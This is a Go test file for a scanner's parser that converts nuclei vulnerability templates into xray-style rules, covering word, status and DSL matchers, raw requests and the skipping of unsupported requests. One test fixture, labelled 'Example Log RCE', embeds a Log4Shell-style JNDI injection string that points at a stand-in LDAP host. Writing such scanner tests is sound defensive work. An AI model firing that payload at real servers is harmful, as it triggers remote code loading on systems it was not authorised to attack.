package poc

import (
	"strings"
	"testing"
)

// Nuclei templates must be consumable by Parse directly (no separate format
// conversion step first). This is the core of the corpus-ingestion capability:
// nuclei has tens of thousands of community templates, and being unable to load
// them means always lagging a step behind.
func TestParseNucleiWordMatcher(t *testing.T) {
	src := `
id: example-cve-0001
info:
  name: Example Log RCE
  author: test
  severity: critical
  tags: cve,rce,example
http:
  - method: GET
    path:
      - "{{BaseURL}}/?x=${jndi:ldap://x.test/a}"
    matchers-condition: and
    matchers:
      - type: word
        words: ["Error", "Exception"]
        condition: or
      - type: status
        status: [200, 500]
`
	p, err := Parse([]byte(src), "test.yaml")
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	if p.Severity != SeverityCritical {
		t.Fatalf("severity = %s, want critical", p.Severity)
	}
	if len(p.Rules) != 1 {
		t.Fatalf("rule count = %d, want 1", len(p.Rules))
	}
	r := p.Rules[0]
	if strings.HasPrefix(r.Request.Path, "http") {
		t.Fatalf("{{BaseURL}} was not stripped, path became an absolute URL: %q", r.Request.Path)
	}
	if !strings.Contains(r.Expression, "&&") {
		t.Fatalf("matchers-condition: and should produce a && join, got: %s", r.Expression)
	}
	if !strings.Contains(r.Expression, "bcontains") || !strings.Contains(r.Expression, "response.status") {
		t.Fatalf("expression does not cover both the word and status matchers: %s", r.Expression)
	}
	if p.Expression != "n00()" {
		t.Fatalf("template-level expression = %q", p.Expression)
	}
}

// Common functions inside a dsl matcher must map to live expressions. Anything
// that cannot be mapped has to make the whole entry skip - a half-finished
// conversion produces rules that "look like a match but decide wrongly".
func TestParseNucleiDSLMatcher(t *testing.T) {
	src := `
id: dsl-test
info:
  name: dsl
  severity: high
http:
  - method: POST
    path: ["/api"]
    body: '{"a":1}'
    headers:
      Content-Type: application/json
    matchers:
      - type: dsl
        dsl:
          - "status_code == 200 && contains(body, 'success')"
          - "len(body) > 100"
`
	p, err := Parse([]byte(src), "dsl.yaml")
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	expr := p.Rules[0].Expression
	if !strings.Contains(expr, "response.status == 200") {
		t.Fatalf("status_code was not mapped: %s", expr)
	}
	if !strings.Contains(expr, `bcontains(b"success")`) {
		t.Fatalf("contains(body,...) was not mapped: %s", expr)
	}
	if !strings.Contains(expr, "len(response.body) > 100") {
		t.Fatalf("len(body) was not mapped: %s", expr)
	}
}

// An inexpressible matcher must invalidate the whole rule rather than degrade
// into "any successful request matches".
func TestParseNucleiSkipsUnsupportedMatcher(t *testing.T) {
	src := `
id: unsupported
info:
  name: x
  severity: low
http:
  - method: GET
    path: ["/"]
    matchers:
      - type: word
        words: ["ok"]
      - type: xpath
        xpath: ["//div"]
`
	if _, err := Parse([]byte(src), "un.yaml"); err == nil {
		t.Fatal("an unconvertible matcher should error out and skip, not produce an empty rule")
	}
}

// Raw request mode: nuclei's raw is a full HTTP request and must be carried over
// verbatim.
func TestParseNucleiRawRequest(t *testing.T) {
	src := `
id: raw-test
info:
  name: raw
  severity: medium
http:
  - raw:
      - |
        GET /admin HTTP/1.1
        Host: {{BaseURL}}
    matchers:
      - type: status
        status: [200]
`
	p, err := Parse([]byte(src), "raw.yaml")
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	if !strings.Contains(p.Rules[0].Request.Raw, "GET /admin") {
		t.Fatalf("raw was not preserved: %q", p.Rules[0].Request.Raw)
	}
}

// An xray template must not be mistaken for nuclei (both carry id/info).
func TestXrayTemplateNotTreatedAsNuclei(t *testing.T) {
	src := `
id: xray-demo
info:
  name: demo
  severity: high
rules:
  r0:
    request:
      method: GET
      path: /
    expression: response.status == 200
expression: r0()
`
	p, err := Parse([]byte(src), "x.yaml")
	if err != nil {
		t.Fatalf("Parse: %v", err)
	}
	if len(p.Rules) != 1 || p.Rules[0].Key != "r0" {
		t.Fatalf("the xray template took the wrong parse path: %+v", p.Rules)
	}
}

// Boolean splitting must only happen at the outermost level: " && " inside a
// string literal must not be treated as a logical operator.
func TestSplitBoolExprRespectsString(t *testing.T) {
	parts, ops, ok := splitBoolExpr("contains(body, 'a && b') && status_code == 200")
	if !ok {
		t.Fatal("the expression should be splittable")
	}
	if len(parts) != 2 || len(ops) != 1 || ops[0] != "&&" {
		t.Fatalf("wrong split result: parts=%v ops=%v", parts, ops)
	}
	if !strings.Contains(parts[0], "a && b") {
		t.Fatalf("the && inside the string literal was split away: %q", parts[0])
	}
}

// Multi-request nuclei templates are common. A request this layer cannot express must be
// dropped on its own, leaving the rest of the template convertible. The converter used to
// carry an error branch whose comment described exactly this policy while doing the
// opposite (returning the error and discarding the whole template); the branch was also
// unreachable, because the per-request converter only ever returned nil.
func TestConvertNucleiDropsUnsupportedRequestNotTemplate(t *testing.T) {
	src := `id: mixed-requests
info:
  name: mixed
  severity: info
requests:
  - method: GET
    path:
      - /no-matcher-here
  - method: GET
    path:
      - /supported
    matchers:
      - type: word
        words:
          - "pong"
`
	p, err := convertNuclei([]byte(src), "mixed-requests.yaml")
	if err != nil {
		t.Fatalf("one unsupported request must not invalidate the template: %v", err)
	}
	if len(p.Rules) != 1 {
		t.Fatalf("rules = %d, want only the supported request", len(p.Rules))
	}
	if !strings.Contains(p.Expression, "n01()") {
		t.Fatalf("expression = %q, want it to reference the second request", p.Expression)
	}
}

// Word matchers are case-sensitive on purpose. Widening them to a case-insensitive
// contains would make exact checks upstream wrote fire on text the author excluded, and
// in this engine a spurious match is what reaches a finding.
func TestConvertNucleiWordMatcherIsCaseSensitive(t *testing.T) {
	src := `id: word-case
info:
  name: word case
  severity: info
http:
  - method: GET
    path:
      - /x
    matchers:
      - type: word
        words:
          - "Pong"
`
	p, err := convertNuclei([]byte(src), "word-case.yaml")
	if err != nil {
		t.Fatalf("convertNuclei: %v", err)
	}
	if len(p.Rules) != 1 {
		t.Fatalf("rules = %d, want 1", len(p.Rules))
	}
	if strings.Contains(p.Rules[0].Expression, "ibcontains") {
		t.Fatalf("expression = %q, want the case-sensitive bcontains", p.Rules[0].Expression)
	}
	if !strings.Contains(p.Rules[0].Expression, "bcontains") {
		t.Fatalf("expression = %q, want a contains match on the word", p.Rules[0].Expression)
	}
}
